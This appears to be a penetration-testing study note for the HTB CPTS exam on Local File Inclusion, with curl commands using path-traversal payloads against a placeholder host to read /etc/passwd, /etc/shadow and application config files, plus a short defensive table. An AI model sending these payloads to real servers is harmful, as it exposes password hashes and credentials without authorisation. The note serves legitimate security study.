```markdown
---
tags:
  - cpts
  - penetration-testing
  - lfi
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# Basic LFI Techniques

> **🎯 Objective:** Understand and exploit Local File Inclusion (LFI) vulnerabilities.

---

## 📋 Overview

Local File Inclusion (LFI) is a web application vulnerability that allows attackers to include and read local files from the server's filesystem. This occurs when applications dynamically include files based on user input without proper validation or sanitization.

**Impact:**
- **Sensitive file disclosure** - Reading system files like `/etc/passwd`, `/etc/shadow`
- **Source code disclosure** - Accessing application source code
- **Configuration file access** - Database credentials, API keys
- **Log file poisoning** - Potential code execution through log injection
- **Remote Code Execution** - Combined with file upload or log poisoning
- **Information gathering** - System enumeration and reconnaissance

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
curl "http://target.com/index.php?language=en"
```

### Service-Specific Enumeration
```bash
# Test for LFI vulnerabilities
curl "http://target.com/index.php?page=../../../../etc/passwd"
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI vulnerability in PHP include functions | Sensitive data exposure | High |
| Unsanitized user input leading to file inclusion | Information disclosure | Medium |

### Misconfiguration Checklist
- [ ] `include()` / `require()` functions without validation
- [ ] Direct access to sensitive files via URL parameters
- [ ] Lack of error handling for file inclusion

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Basic LFI Exploitation
```bash
# Test basic LFI
curl "http://target.com/index.php?language=/etc/passwd"
```

### Attack Vector 2: Path Traversal Techniques
```bash
# Use path traversal sequences
curl "http://target.com/index.php?page=../../../../../../../etc/passwd"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Read sensitive files for further exploitation
curl "http://target.com/index.php?file=/etc/shadow"
```

### Persistence & Lateral Movement
```bash
# Access application-specific configuration files
curl "http://target.com/index.php?page=../../../../var/www/html/config.php"
```

---

## 🗺️ Exam Mental Model

```text
LFI -> Vulnerable Code Examples -> Path Traversal Techniques -> Common Readable Files -> HTB Academy Basic LFI Labs -> LFI Discovery and Testing -> LFI Troubleshooting & Common Mistakes -> Tools and Resources
```

> [!SUCCESS] LFI Rule of Thumb
> Always test for path traversal sequences and null byte injection.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Direct file access via URL parameters | Monitor HTTP requests with suspicious paths | Sanitize user input, validate file paths |
| Path traversal using `../` sequences | Analyze error logs for path traversal attempts | Use web application firewalls (WAF) to block LFI |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Identify parameters that might include files.
> 2. Test common system and configuration files using path traversal techniques.
> 3. Analyze error messages for clues about file paths.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[PHP Vulnerabilities]]
- [[Path Traversal]]

---

## 🧪 Practice

- [ ] HTB Room: Basic LFI
- [ ] CTF Challenge: LFI Exploitation
- [ ] Reproduce exploit manually without tools
```